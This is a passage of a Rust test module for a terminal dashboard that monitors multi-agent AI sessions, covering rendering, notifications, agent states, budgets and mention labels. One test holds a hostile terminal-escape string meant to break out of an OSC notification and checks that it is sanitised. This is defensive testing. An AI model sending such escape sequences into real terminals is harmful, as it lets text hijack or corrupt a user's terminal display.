        assert_eq!(stamp_text(1_796_724_000_000, -5 * 3600, now, -5 * 3600), "05:00");
        assert_eq!(stamp_text(1_796_652_120_000, 0, now, 0), "7 Dec 14:02");
        assert_eq!(stamp_text(1_767_225_540_000, 0, now, 0), "31 Dec 2025 23:59");
        // 7 Dec 23:30 UTC is already the 8th at UTC+1: no date
        assert_eq!(stamp_text(1_796_686_200_000, 3600, now, 3600), "00:30");
        assert_eq!(stamp_text(1_796_686_200_000, 0, now, 0), "7 Dec 23:30");
        assert_eq!(civil_of_days(0), (1970, 1, 1));
        assert_eq!(civil_of_days(19_782), (2024, 2, 29));
    }

    /// Drawn: a three-line input shows as three rows with the cursor on the third, and a card's
    /// header and a notice carry their time at the right edge.
    #[test]
    fn the_cockpit_draws_a_three_line_input_and_timed_headers() {
        let now = kernel::kernel::wall_clock();
        let mut app = bare_app("first line\nsecond\nthird!");
        app.main_feed.push(FeedItem {
            kind: FeedKind::Agent,
            author: "builder 1234abcd".into(),
            meta: String::new(),
            body: "built it".into(),
            quoted: None,
            orchestrator: false,
            at: Some(now),
            recipients: Vec::new(),
            mentions: Vec::new(),
            mention_event: None,
        });
        app.main_feed.push(FeedItem {
            kind: FeedKind::Milestone,
            author: "builder 1234abcd".into(),
            meta: String::new(),
            body: "review submitted".into(),
            quoted: None,
            orchestrator: false,
            at: Some(now),
            recipients: Vec::new(),
            mentions: Vec::new(),
            mention_event: None,
        });
        let stamp = feed_stamp(Some(now), now, local_offset_s(now));
        let mut terminal = Terminal::new(ratatui::backend::TestBackend::new(80, 30)).unwrap();
        terminal.draw(|f| draw(f, &mut app)).unwrap();
        let buf = terminal.backend().buffer().clone();
        let rows: Vec<String> = (0..buf.area.height).map(|y| (0..buf.area.width).map(|x| buf[(x, y)].symbol()).collect::<String>()).collect();

        let first = rows.iter().position(|r| r.contains("│first line")).unwrap_or_else(|| panic!("no composer row: {rows:#?}"));
        assert!(rows[first + 1].contains("│second"), "{rows:#?}");
        assert!(rows[first + 2].contains("│third!"), "{rows:#?}");
        assert!(rows[first + 3].contains("╰"), "the box closes after three rows: {rows:#?}");
        let cursor = terminal.get_cursor_position().unwrap();
        assert_eq!((cursor.x, cursor.y), (1 + "third!".len() as u16, first as u16 + 2));

        let header = rows.iter().find(|r| r.contains("╭─ builder 1234abcd")).unwrap_or_else(|| panic!("no header: {rows:#?}"));
        assert!(header.trim_end().trim_end_matches('│').trim_end().ends_with(&format!("─ {stamp}")), "time at the header's right: {header:?}");
        let notice = rows.iter().find(|r| r.contains("review submitted")).unwrap();
        assert!(notice.trim_end().trim_end_matches('│').trim_end().ends_with(&stamp), "time at the notice's right: {notice:?}");
        let (h, n) = (header.find(&stamp).unwrap(), notice.find(&stamp).unwrap());
        assert_eq!(header[..h].chars().count(), notice[..n].chars().count(), "the times line up");
    }

    #[test]
    fn notification_protocol_detection_and_osc_sanitization_are_safe() {
        assert_eq!(detect_protocol("ghostty", false, false, false), NotifyProtocol::Osc777);
        assert_eq!(detect_protocol("WezTerm", false, false, false), NotifyProtocol::Osc777);
        assert_eq!(detect_protocol("iTerm.app", false, false, false), NotifyProtocol::Osc9);
        assert_eq!(detect_protocol("xterm", true, false, false), NotifyProtocol::Osc99);
        assert_eq!(detect_protocol("Apple_Terminal", false, false, false), NotifyProtocol::BellOnly);

        // Escape characters, BEL, C1 ST, newlines, and semicolons cannot break out of OSC.
        let hostile = "ekip\x1b]0;evil\x07\u{009c}\nline2;\ttab";
        assert_eq!(sanitize_notify(hostile, 64), "ekip]0,evil line2, tab");
        assert_eq!(sanitize_notify("abcdefghij", 5), "abcde");

        let seq777 = format_notification(NotifyProtocol::Osc777, false, "ekip · repo", "Hold; waiting\x07!");
        assert_eq!(seq777, "\x1b]777;notify;ekip · repo;Hold, waiting!\x1b\\");

        let seq9 = format_notification(NotifyProtocol::Osc9, false, "ekip", "orchestrator replied");
        assert_eq!(seq9, "\x1b]9;ekip: orchestrator replied\x1b\\");

        let seq99 = format_notification(NotifyProtocol::Osc99, false, "ekip", "budget reached");
        assert_eq!(seq99, "\x1b]99;i=1:d=0:p=title;ekip\x1b\\\x1b]99;i=1:d=1:p=body;budget reached\x1b\\");

        assert_eq!(format_notification(NotifyProtocol::BellOnly, false, "ekip", "hi"), "\x07");

        let seq_tmux = format_notification(NotifyProtocol::Osc777, true, "ekip", "hi");
        assert!(seq_tmux.starts_with("\x07\x1bPtmux;\x1b\x1b]777;notify;ekip;hi\x1b\x1b\\\x1b\\"), "{seq_tmux:?}");
    }

    #[test]
    fn notifier_respects_mode_focus_and_cooldown_while_prioritizing_holds() {
        let mut n = Notifier { protocol: NotifyProtocol::Osc777, in_tmux: false, last: None };
        let t0 = Instant::now();

        // Unfocused mode suppresses while focused, sends while unfocused.
        assert!(!n.should_send(NotifyMode::Unfocused, true, NotifyKind::MainReply, t0));
        assert!(n.should_send(NotifyMode::Unfocused, false, NotifyKind::MainReply, t0));
        // Always mode sends even while focused; Off suppresses everything except Test.
        assert!(n.should_send(NotifyMode::Always, true, NotifyKind::MainReply, t0));
        assert!(!n.should_send(NotifyMode::Off, false, NotifyKind::Hold, t0));
        assert!(n.should_send(NotifyMode::Off, true, NotifyKind::Test, t0));

        // Cooldown suppresses duplicate replies, but a Hold breaks through a non-Hold cooldown.
        n.last = Some((t0, NotifyKind::MainReply));
        let t1 = t0 + Duration::from_secs(1);
        assert!(!n.should_send(NotifyMode::Unfocused, false, NotifyKind::MainReply, t1));
        assert!(!n.should_send(NotifyMode::Unfocused, false, NotifyKind::Alert, t1));
        assert!(n.should_send(NotifyMode::Unfocused, false, NotifyKind::Hold, t1));

        // After cooldown elapses, notifications send again.
        let t2 = t0 + NOTIFY_COOLDOWN;
        assert!(n.should_send(NotifyMode::Unfocused, false, NotifyKind::MainReply, t2));
    }

    #[test]
    fn blocking_node_notes_trigger_notify_and_transient_ones_do_not() {
        use kernel::node::Note;
        let id = "a".repeat(64);
        assert!(NodeNote::of(&Note::Budget { used: 100, per_day: 100 }).notify);
        let held = NodeNote::of(&Note::HeldForBudget { name: "build.lead".into(), about: kernel::node::About::Post { by: "build.verifier".into(), space: "build.desk".into(), words: "pass".into(), more: 2 } });
        assert!(held.alert && held.said.ends_with("a post by build.verifier in build.desk, and 2 more"), "{held:?}");
        assert_eq!(held.quoted.as_deref(), Some("pass"), "a post's words are quoted, never the node's");
        assert!(NodeNote::of(&Note::Ceiling { spent: 10, per_day: 10 }).notify);
        assert!(NodeNote::of(&Note::Scripts { opened: 5, per_day: 5 }).notify);
        assert!(NodeNote::of(&Note::Stuck { agent: id.clone(), gate: id.clone(), refused: 3 }).notify);
        assert!(NodeNote::of(&Note::CannotRun { agent: id.clone(), why: "missing body".into() }).notify);
        assert!(NodeNote::of(&Note::GaveUp { agent: id.clone(), tries: 13 }).notify);

        assert!(!NodeNote::of(&Note::Closed { agent: id.clone(), wake: id.clone(), how: How::Failed, detail: "boom".into() }).notify);
        assert!(!NodeNote::of(&Note::Judged { claim: id.clone(), admitted: false, why: Some("fail".into()) }).notify);
        assert!(!NodeNote::of(&Note::Opened { agent: id.clone(), wake: id.clone() }).notify);
    }

    #[test]
    fn unread_main_badge_draws_in_header_and_nav_and_clears_on_focus() {
        let mut app = bare_app("");
        app.snap.spaces = vec![
            SpaceRow { name: "main".into(), count: 3, badge: String::new(), id: String::new(), },
            SpaceRow { name: "work".into(), count: 5, badge: String::new(), id: String::new(), },
        ];
        // Focused on #main: no unread badge incremented.
        app.mark_main_unread();
        assert_eq!(app.unread_main, 0);

        // Viewing #work: new #main activity increments unread badge.
        app.active_space = "work".into();
        app.mark_main_unread();
        app.mark_main_unread();
        assert_eq!(app.unread_main, 2);

        let mut terminal = Terminal::new(ratatui::backend::TestBackend::new(130, 24)).unwrap();
        terminal.draw(|f| draw(f, &mut app)).unwrap();
        let buf = terminal.backend().buffer().clone();
        let rows: Vec<String> = (0..buf.area.height).map(|y| (0..buf.area.width).map(|x| buf[(x, y)].symbol()).collect::<String>()).collect();
        assert!(rows[0].contains("2 new in #main"), "header badge: {:?}", rows[0]);
        assert!(rows.iter().any(|r| r.contains("#main 3 +2")), "nav unread badge: {rows:#?}");

        // Returning to #main while focused clears the unread count.
        app.active_space = "main".into();
        app.clear_unread_if_viewing_main();
        assert_eq!(app.unread_main, 0);

        // Muted indicator appears in the header when notify_mode is Off.
        app.notify_mode = NotifyMode::Off;
        terminal.draw(|f| draw(f, &mut app)).unwrap();
        let buf = terminal.backend().buffer().clone();
        let header: String = (0..buf.area.width).map(|x| buf[(x, 0)].symbol()).collect();
        assert!(header.contains("notify off"), "muted badge: {header:?}");
    }
    #[test]
    fn tree_puts_each_agent_under_its_spawner() {
        let row = |key: &str, parent: Option<&str>| ThreadRow {
            label: format!("n-{key} {key}"),
            key: key.into(),
            parent: parent.map(String::from),
            body: "b".into(),
            model: None,
            effort: None,
            role: None,
            state: AgentState::Armed,
            elapsed_s: 0,
            tool_calls: 0,
            last_tool: None,
            sessions: 1,
            tokens: 0,
            estimated: 0,
            live_estimate: 0,
            unreported: 0,
            last_failed: None,
            waits: Vec::new(),
        };
        // flat order has the grandchild before its parent; a person spawned the root; a cycle ends
        let rows = vec![row("c", Some("b")), row("a", Some("person")), row("b", Some("a")), row("d", Some("a")), row("x", Some("y")), row("y", Some("x"))];
        let order: Vec<(usize, &str)> = tree_order(&rows).into_iter().map(|(d, t)| (d, t.key.as_str())).collect();
        assert_eq!(order, vec![(0, "a"), (1, "b"), (2, "c"), (1, "d")]);
        let text: Vec<String> = tree_lines(&rows, 0, 80).iter().map(|l| l.spans.iter().map(|s| s.content.to_string()).collect()).collect();
        assert!(text[0].starts_with("○ ") && text[1].starts_with("└ ") && text[2].starts_with("  └ "), "{text:?}");

        // Ctrl-G applies in tree mode: a cleanly-ended unarmed agent is hidden until Unarmed is shown,
        // while a failed unarmed agent stays visible.
        let mut rows = vec![row("a", None), row("b", Some("a")), row("c", Some("a"))];
        rows[1].state = AgentState::Unarmed;
        rows[2].state = AgentState::Unarmed;
        rows[2].last_failed = Some("failed");
        let keys = |show: bool| -> Vec<String> { tree_order(&tree_threads(&rows, show)).iter().map(|(_, t)| t.key.clone()).collect() };
        assert_eq!(keys(false), vec!["a", "c"]);
        assert_eq!(keys(true), vec!["a", "b", "c"]);
    }

    #[test]
    fn build_snapshot_classifies_agent_states_and_applies_budget_basis() {
        use kernel::agent::Give;
        use kernel::lens::Caps;
        use kernel::wake::Trigger;
        use kernel::What;
        use std::collections::BTreeMap;

        let root = std::env::temp_dir().join(format!("ekip-snap-{}-{}", std::process::id(), kernel::kernel::wall_clock()));
        let folder = root.join("swarm");
        std::fs::create_dir_all(&folder).unwrap();
        let mut k = Kernel::init_with(&folder, "ada", kernel::Setup { state: Some(root.join("state")), ..kernel::Setup::default() }).unwrap();
        k.budget_basis = Basis::Uncached;
        let ada = k.session_as("ada").unwrap();
        let main = ada.create_space("main", kernel::Rule::Open, None).unwrap();
        let grants = [Give::new(What::Read, Some(&main), false), Give::new(What::Write, Some(&main), false)];

        let spec = body::Spec { acp: vec![std::env::current_exe().unwrap().display().to_string()], model: Some("opus".into()), effort: Some("high".into()), ..Default::default() };
        body::set_bodies(&k.store, &BTreeMap::from([("claude".to_string(), spec)])).unwrap();
        let pending = ada.spawn(Some("pending"), "never ran", "claude", &grants, None).unwrap();
        let crashed = ada.spawn(Some("crashed"), "fails unarmed", "claude", &grants, None).unwrap();
        let clean = ada.spawn(Some("clean"), "ends unarmed", "claude", &grants, None).unwrap();
        let armed = ada.spawn(Some("armed"), "subscribes", "claude", &grants, None).unwrap();
        let live_agent = ada.spawn(Some("runner"), "currently running", "claude", &grants, None).unwrap();
        let db_open = ada.spawn(Some("restarting"), "open in db only", "claude", &grants, None).unwrap();

        // db_open: open session in the log, but absent from live.json (e.g. during node restart)
        let db_open_key = k.store.load_agent_key("restarting").unwrap();
        k.open_wake(&db_open, &db_open_key, &[Trigger::Spawn], false, &Caps::default()).unwrap();

        // crashed: 1 failed session, no subscription
        let crashed_key = k.store.load_agent_key("crashed").unwrap();
        let w1 = k.open_wake(&crashed, &crashed_key, &[Trigger::Spawn], false, &Caps::default()).unwrap().wake;
        k.close_wake(&w1, How::Failed, &BTreeMap::new()).unwrap();

        // clean: 1 ended session with cache-heavy reported tokens, no subscription
        let clean_key = k.store.load_agent_key("clean").unwrap();
        let w2 = k.open_wake(&clean, &clean_key, &[Trigger::Spawn], false, &Caps::default()).unwrap().wake;
        let usage = BTreeMap::from([
            ("reported_tokens".into(), 6_104_149),
            ("reported_input".into(), 102),
            ("reported_cached_write".into(), 145_588),
            ("reported_cached_read".into(), 5_923_087),
            ("reported_output".into(), 35_372),
        ]);
        k.close_wake(&w2, How::Ended, &usage).unwrap();

        // armed: 1 ended session with context_sum estimate only, plus mention subscription
        let armed_key = k.store.load_agent_key("armed").unwrap();
        let w3 = k.open_wake(&armed, &armed_key, &[Trigger::Spawn], false, &Caps::default()).unwrap().wake;
        k.session(armed_key.clone()).subscribe(&Filter { tags: vec![kernel::lens::mention(&armed.key)], ..Default::default() }, None).unwrap();
        k.close_wake(&w3, How::Ended, &BTreeMap::from([("context_sum".into(), 22_000)])).unwrap();

        // runner: live open session written in live.json with provisional estimate
        let runner_key = k.store.load_agent_key("runner").unwrap();
        let w4 = k.open_wake(&live_agent, &runner_key, &[Trigger::Spawn], false, &Caps::default()).unwrap().wake;
        let live_rows = vec![LiveSession {
            progress: Default::default(),
            budget_estimate: Some(12_345),
            budget_basis: Default::default(),
            wake: w4,
            agent: live_agent.id.clone(),
            key: live_agent.key.clone(),
            label: Some("runner".into()),
            body: "claude".into(),
            opened_at: kernel::kernel::wall_clock(),
            turns: 1,
            tool_calls: 2,
            last_tool: Some("read_file".into()),
            model: None,
        }];
        std::fs::write(k.store.state.join("live.json"), serde_json::to_vec(&live_rows).unwrap()).unwrap();

        let who = Who::of(&k, Some(&ada.id())).unwrap();
        let snap = build_snapshot(&k, &ada, "swarm", &who, 1_000).unwrap();
        let by_key = |key: &str| snap.threads.iter().find(|t| t.key == key).unwrap();

        let r_pending = by_key(&pending.key);
        assert_eq!(r_pending.state, AgentState::Pending);
        assert!(!r_pending.collapsed());
        assert_eq!(r_pending.waits, vec!["not yet run"]);

        let r_crashed = by_key(&crashed.key);
        assert_eq!(r_crashed.state, AgentState::Unarmed);
        assert_eq!(r_crashed.last_failed, Some("failed"));
        assert!(!r_crashed.collapsed(), "failed unarmed agent must not collapse");
        assert_eq!(r_crashed.waits, vec!["unarmed"]);
        assert_eq!(r_crashed.unreported, 1);

        let r_clean = by_key(&clean.key);
        assert_eq!(r_clean.state, AgentState::Unarmed);
        assert!(r_clean.collapsed(), "cleanly ended unarmed agent collapses under Unarmed");
        assert_eq!(r_clean.tokens, 6_104_149 - 5_923_087, "per-agent tokens follow Uncached budget_basis");

        let r_armed = by_key(&armed.key);
        assert_eq!(r_armed.state, AgentState::Armed);
        assert_eq!(r_armed.tokens, 0);
        assert_eq!(r_armed.estimated, 22_000, "context_sum kept separate from reported tokens");

        let r_live = by_key(&live_agent.key);
        assert_eq!(agent_model(r_live), "opus · high");
        assert!(snap.bodies.contains(&"claude (opus·high)".to_string()));
        assert_eq!(r_live.state, AgentState::Running);
        assert_eq!(r_live.live_estimate, 12_345, "live budget estimate surfaced on running card");

        let r_db_open = by_key(&db_open.key);
        assert_eq!(r_db_open.state, AgentState::Running, "open session missing from live.json stays Running");
        assert!(!r_db_open.collapsed(), "open session missing from live.json must not collapse as Unarmed");

        // The log can advance before the node replaces its activity snapshot.
        k.close_wake(&live_rows[0].wake, How::Ended, &usage).unwrap();
        let closed = build_snapshot(&k, &ada, "swarm", &who, 1_000).unwrap();
        let row = closed.threads.iter().find(|t| t.key == live_agent.key).unwrap();
        assert_eq!(row.state, AgentState::Unarmed);
        assert_eq!(row.live_estimate, 0);
        assert!(closed.live.is_empty() && closed.live_names.is_empty());

        // The same agent can start again while the file still describes its first wake.
        k.open_wake(&live_agent, &runner_key, &[Trigger::Spawn], false, &Caps::default()).unwrap();
        let next = build_snapshot(&k, &ada, "swarm", &who, 1_000).unwrap();
        let row = next.threads.iter().find(|t| t.key == live_agent.key).unwrap();
        assert_eq!(row.state, AgentState::Running);
        assert_eq!((row.tool_calls, row.live_estimate, row.last_tool.as_deref()), (0, 0, None));
        assert!(next.live.is_empty() && next.live_names.is_empty());

        std::fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn hold_header_keeps_tainted_badge_visible_with_long_label() {
        let long_label = format!("{} 1234abcd", "a".repeat(64));
        let mut h = hold("e5", true);
        h.tainted = true;
        h.by = long_label;
        for width in [48usize, 64, 80] {
            let line = hold_header_line(&h, false, 50, 5, 10, width);
            let rendered: String = line.spans.iter().map(|s| s.content.as_ref()).collect();
            let rendered_w = rendered.chars().count();
            assert!(rendered.contains("[tainted]"), "width {width}: missing [tainted] in {rendered:?}");
            let taint_end = rendered.find("[tainted]").unwrap() + "[tainted]".len();
            assert!(taint_end <= width, "width {width}: [tainted] pushed past width: {rendered:?}");
            assert!(rendered.contains("1234abcd"), "width {width}: missing key prefix in {rendered:?}");
            assert!(rendered_w <= width, "width {width}: header overflowed ({rendered_w} > {width}): {rendered:?}");
        }
    }

    #[test]
    fn blob_preview_caps_line_length_and_skips_oversized_blobs() {
        let root = std::env::temp_dir().join(format!("ekip-tui-blob-preview-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();
        let k = Kernel::init(&root, "ada").unwrap();
        let ada = k.session_as("ada").unwrap();
        let space = ada.create_space("work", kernel::Rule::Open, None).unwrap();
        // 10 KiB single-line text blob (exceeds 4 KiB inline limit so stored as Body::Blob)
        let med_body = "x".repeat(10_000);
        let med_ev = ada.emit(&space, med_body.as_str(), &[], &[], None, None).unwrap();
        let med_hash = match &med_ev.body {
            kernel::Body::Blob(b) => b.blob.clone(),
            _ => panic!("expected blob"),
        };
        // 300 KiB single-line text blob (exceeds BLOB_PREVIEW_MAX_BYTES)
        let huge_body = "y".repeat(300 * 1024);
        let huge_ev = ada.emit(&space, huge_body.as_str(), &[], &[], None, None).unwrap();
        let huge_hash = match &huge_ev.body {
            kernel::Body::Blob(b) => b.blob.clone(),
            _ => panic!("expected blob"),
        };
        // Multi-line text blob (> 18 lines, > 4 KiB)
        let many_body = (0..25).map(|i| format!("line-{i:02} {}", "z".repeat(200))).collect::<Vec<_>>().join("\n");
        let many_ev = ada.emit(&space, many_body.as_str(), &[], &[], None, None).unwrap();
        let many_hash = match &many_ev.body {
            kernel::Body::Blob(b) => b.blob.clone(),
            _ => panic!("expected blob"),
        };
        let who = Who::of(&k, None).unwrap();
        let items = load_space_feed(&k, &ada, &who, "work");
        assert_eq!(items.len(), 3);
        let medium = &items[0].body;
        assert!(medium.lines().all(|l| l.chars().count() <= 250), "line not capped: len={}", medium.lines().map(|l| l.chars().count()).max().unwrap_or(0));
        assert!(medium.contains(&format!("fetch {med_hash}")), "expected full hash fetch hint in truncated preview: {medium:?}");
        let huge = &items[1].body;
        assert!(huge.len() < 200, "oversized blob should not be expanded inline: len={}", huge.len());
        assert!(huge.contains("large blob") && huge.contains(&format!("fetch {huge_hash}")), "expected large blob note: {huge:?}");
        let many = &items[2].body;
        assert!(many.contains(&format!("fetch {many_hash}")), "expected full hash fetch hint in multi-line preview: {many:?}");
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn mention_reach_in_space_feed_distinguishes_states_hides_passed_and_leaks_no_filters() {
        use kernel::agent::Give;
        use kernel::lens::{mention, Caps};
        use kernel::wake::Trigger;
        use kernel::What;
        use std::collections::BTreeMap;

        let root = std::env::temp_dir().join(format!("ekip-tui-mention-feed-{}-{}", std::process::id(), kernel::kernel::wall_clock()));
        let folder = root.join("swarm");
        std::fs::create_dir_all(&folder).unwrap();
        let k = Kernel::init_with(&folder, "ada", kernel::Setup { state: Some(root.join("state")), ..kernel::Setup::default() }).unwrap();
        let ada = k.session_as("ada").unwrap();
        let work = ada.create_space("work", kernel::Rule::Open, None).unwrap();
        let rw = [Give::new(What::Read, Some(&work), false), Give::new(What::Write, Some(&work), false)];

        let sender = ada.spawn_labelled(Some("sender"), Some("sender"), "ask", "claude", &rw, None).unwrap();
        let unarmed = ada.spawn_labelled(Some("unarmed"), Some("unarmed"), "idle", "claude", &rw, None).unwrap();
        let other = ada.spawn_labelled(Some("other"), Some("other"), "elsewhere", "claude", &rw, None).unwrap();
        let armed = ada.spawn_labelled(Some("armed"), Some("armed"), "listening", "claude", &rw, None).unwrap();
        let running = ada.spawn_labelled(Some("running"), Some("running"), "busy", "claude", &rw, None).unwrap();
        let pending = ada.spawn_labelled(Some("pending"), Some("pending"), "never ran", "claude", &rw, None).unwrap();
        let blind = ada.spawn_labelled(Some("blind"), Some("blind"), "no read", "claude", &[], None).unwrap();
        let counter = ada.spawn_labelled(Some("counter"), Some("counter"), "counts", "claude", &rw, None).unwrap();

        let close_once = |agent: &kernel::agent::Agent, name: &str| {
            let key = k.store.load_agent_key(name).unwrap();
            let w = k.open_wake(agent, &key, &[Trigger::Spawn], false, &Caps::default()).unwrap().wake;
            k.close_wake(&w, How::Ended, &BTreeMap::new()).unwrap();
            key
        };
        let sender_key = close_once(&sender, "sender");
        let _unarmed_key = close_once(&unarmed, "unarmed");

        // other: armed for a private tag that must never appear in the TUI mention line
        let other_key = k.store.load_agent_key("other").unwrap();
        let w = k.open_wake(&other, &other_key, &[Trigger::Spawn], false, &Caps::default()).unwrap().wake;
        k.session(other_key).subscribe(&Filter { tags: vec!["secret-private-filter".into()], ..Default::default() }, None).unwrap();
        k.close_wake(&w, How::Ended, &BTreeMap::new()).unwrap();

        // armed: subscribed to its own mentions
        let armed_key = k.store.load_agent_key("armed").unwrap();
        let w = k.open_wake(&armed, &armed_key, &[Trigger::Spawn], false, &Caps::default()).unwrap().wake;
        k.session(armed_key.clone()).subscribe(&Filter { tags: vec![mention(&armed.key)], ..Default::default() }, None).unwrap();
        k.close_wake(&w, How::Ended, &BTreeMap::new()).unwrap();

        // running: currently open session, nothing armed
        let running_key = k.store.load_agent_key("running").unwrap();
        let _open = k.open_wake(&running, &running_key, &[Trigger::Spawn], false, &Caps::default()).unwrap();

        // blind: ran once, has no read grant on #work
        let _blind_key = close_once(&blind, "blind");

        // counter: count-2 subscription on #work mentions
        let counter_key = k.store.load_agent_key("counter").unwrap();
        let w = k.open_wake(&counter, &counter_key, &[Trigger::Spawn], false, &Caps::default()).unwrap().wake;
        k.session(counter_key).subscribe_counted(&Filter { tags: vec![mention(&counter.key)], ..Default::default() }, None, 2).unwrap();
        k.close_wake(&w, How::Ended, &BTreeMap::new()).unwrap();

        // Sender posts one message mentioning every peer, the person, and an unknown key (plus a duplicate).
        let ghost = "a".repeat(64);
        let tags = vec![
            mention(&unarmed.key),
            mention(&unarmed.key),
            mention(&other.key),
            mention(&armed.key),
            mention(&running.key),
            mention(&pending.key),
            mention(&blind.key),
            mention(&counter.key),
            mention(&ada.id()),
            mention(&ghost),
        ];
        k.session(sender_key).emit(&work, "please review", &[], &tags, None, None).unwrap();

        let who = Who::of(&k, Some(&ada.id())).unwrap();
        let items = load_space_feed(&k, &ada, &who, "work");
        assert_eq!(items.len(), 1);
        let labels: Vec<(String, String)> = items[0].mentions.iter().map(|m| (m.name.clone(), m.label())).collect();
        assert_eq!(labels.len(), 9, "duplicate mention must be deduped: {labels:?}");
        assert_eq!(labels[0].1, "wake no (unarmed)");
        assert_eq!(labels[1].1, "wake no (armed elsewhere)");
        assert_eq!(labels[2].1, "wake yes");
        assert_eq!(labels[3].1, "wake not yet (running)");
        assert_eq!(labels[4].1, "wake yes (pending)");
        assert_eq!(labels[5].1, "wake no (cannot read)");
        assert_eq!(labels[6].1, "wake counts");
        assert_eq!(labels[7], ("you".into(), "person".into()));
        assert_eq!(labels[8].1, "unknown");
        // Privacy: neither private filter tags nor count progress appear in rendered labels.
        let joined: String = labels.iter().map(|(n, l)| format!("{n}: {l}")).collect::<Vec<_>>().join(" | ");
        assert!(!joined.contains("secret-private-filter"), "leaked private filter: {joined}");
        assert!(!joined.contains("1 of 2"), "leaked count progress: {joined}");

        // Once `armed` wakes past the event, its mention becomes `passed` and is omitted from the card.
        let w2 = k.open_wake(&armed, &armed_key, &[Trigger::Spawn], false, &Caps::default()).unwrap().wake;
        k.close_wake(&w2, How::Ended, &BTreeMap::new()).unwrap();
        let after = load_space_feed(&k, &ada, &who, "work");
        assert!(!after[0].mentions.iter().any(|m| m.name.starts_with("armed ")), "passed mention should be omitted: {:?}", after[0].mentions);
        assert!(after[0].mentions.iter().any(|m| m.name.starts_with("unarmed ") && m.label() == "wake no (unarmed)"));

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn composer_send_flashes_mention_reach_and_refreshes_when_target_wakes() {
        use kernel::agent::Give;
        use kernel::lens::Caps;
        use kernel::wake::Trigger;
        use kernel::What;
        use std::collections::BTreeMap;

        let root = std::env::temp_dir().join(format!("ekip-tui-composer-mention-{}-{}", std::process::id(), kernel::kernel::wall_clock()));
        let folder = root.join("swarm");
        std::fs::create_dir_all(&folder).unwrap();
        let k = Kernel::init_with(&folder, "ada", kernel::Setup { state: Some(root.join("state")), ..kernel::Setup::default() }).unwrap();
        let ada = k.session_as("ada").unwrap();
        let main = ada.create_space("main", kernel::Rule::Open, None).unwrap();
        let rw = [Give::new(What::Read, Some(&main), false), Give::new(What::Write, Some(&main), false)];
        let orch = ada.spawn_labelled(Some("orchestrator"), Some("orchestrator"), "lead", "claude", &rw, None).unwrap();
        let orch_key = k.store.load_agent_key("orchestrator").unwrap();
        let w = k.open_wake(&orch, &orch_key, &[Trigger::Spawn], false, &Caps::default()).unwrap().wake;
        k.close_wake(&w, How::Ended, &BTreeMap::new()).unwrap();

        let mut app = bare_app("please check status");
        app.snap.spaces = vec![SpaceRow { name: "main".into(), badge: String::new(), count: 0, id: String::new(), }];
        let mut notifier = Notifier { protocol: NotifyProtocol::BellOnly, in_tmux: false, last: None };
        let enter = KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE);
        handle_key(&k, &ada, Some("ada"), Some(&ada.id()), &main, &mut app, &mut notifier, "test", enter).unwrap();

        let flash = app.status_flash.as_ref().map(|(s, _)| s.as_str()).unwrap_or("");
        assert!(flash.starts_with("sent · orchestrator "), "expected composer mention flash, got {flash:?}");
        assert!(flash.contains("wake yes"), "person mention of unarmed orchestrator must report wake yes: {flash:?}");
        assert_eq!(app.main_feed.len(), 1);
        assert_eq!(app.main_feed[0].mentions.len(), 1);
        assert_eq!(app.main_feed[0].mentions[0].label(), "wake yes");
        assert!(app.main_feed[0].mention_event.is_some());

        // When orchestrator wakes past the person's message, refresh clears the live mention marker.
        let w2 = k.open_wake(&orch, &orch_key, &[Trigger::Spawn], false, &Caps::default()).unwrap().wake;
        let who = Who::of(&k, Some(&ada.id())).unwrap();
        refresh_main_mentions(&k, &who, &mut app.main_feed);
        assert!(app.main_feed[0].mentions.is_empty(), "passed mention must clear on refresh: {:?}", app.main_feed[0].mentions);
        assert!(app.main_feed[0].mention_event.is_none());

        // Sending while orchestrator is running flashes the running/steer distinction.
        app.input = "mid-session note".into();
        app.cursor_char = app.input.chars().count();
        handle_key(&k, &ada, Some("ada"), Some(&ada.id()), &main, &mut app, &mut notifier, "test", enter).unwrap();
        let flash2 = app.status_flash.as_ref().map(|(s, _)| s.as_str()).unwrap_or("");
        assert!(flash2.contains("wake yes (running, steers)"), "expected running steer flash, got {flash2:?}");
        k.close_wake(&w2, How::Ended, &BTreeMap::new()).unwrap();

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn mention_indicators_render_on_cards_and_blocked_milestones() {
        let now = kernel::kernel::wall_clock();
        let mut app = bare_app("");
        app.main_feed.push(FeedItem {
            kind: FeedKind::Agent,
            author: "orchestrator 9706cc9b".into(),
            meta: String::new(),
            body: "please review".into(),
            quoted: None,
            orchestrator: true,
            at: Some(now),
            recipients: Vec::new(),
            mentions: vec![MentionNote { name: "codex-peer 70a799f0".into(), wake: "no", detail: Some("unarmed") }],
            mention_event: None,
        });
        app.main_feed.push(FeedItem {
            kind: FeedKind::Milestone,
            author: "[work] orchestrator 9706cc9b".into(),
            meta: String::new(),
            body: "review request".into(),
            quoted: None,
            orchestrator: false,
            at: Some(now),
            recipients: Vec::new(),
            mentions: vec![
                MentionNote { name: "neon-peer a2f5cd5f".into(), wake: "yes", detail: None },
                MentionNote { name: "codex-peer 70a799f0".into(), wake: "no", detail: Some("unarmed") },
            ],
            mention_event: None,
        });

        let mut terminal = Terminal::new(ratatui::backend::TestBackend::new(110, 24)).unwrap();
        terminal.draw(|f| draw(f, &mut app)).unwrap();
        let buf = terminal.backend().buffer().clone();
        let screen: String = (0..buf.area.height)
            .map(|y| (0..buf.area.width).map(|x| buf[(x, y)].symbol()).collect::<String>())
            .collect::<Vec<_>>()
            .join("\n");

        assert!(screen.contains("│ → codex-peer 70a799f0: wake no (unarmed)"), "card missing mention line:\n{screen}");
        assert!(screen.contains("    → codex-peer 70a799f0: wake no (unarmed)"), "milestone missing blocked mention line:\n{screen}");
        assert!(!screen.contains("neon-peer a2f5cd5f: wake yes"), "milestone should stay quiet for waking mentions:\n{screen}");
    }

    #[test]
    fn owed_panel_and_header_badge_highlight_overdue_and_failed_schedules() {
        let now = 1_700_000_600_000u64;
        let mut app = bare_app("");
        app.snap.schedules_at_ms = now;
        app.snap.schedules = vec![
            kernel::agent::Schedule {
                sub: "s1".into(),
                by: "1111aaaa".repeat(8),
                label: Some("healthy-bot".into()),
                filter: None,
                every: Some(3_600_000),
                next: Some(now + 600_000),
                last_fired: Some(now - 3_000_000),
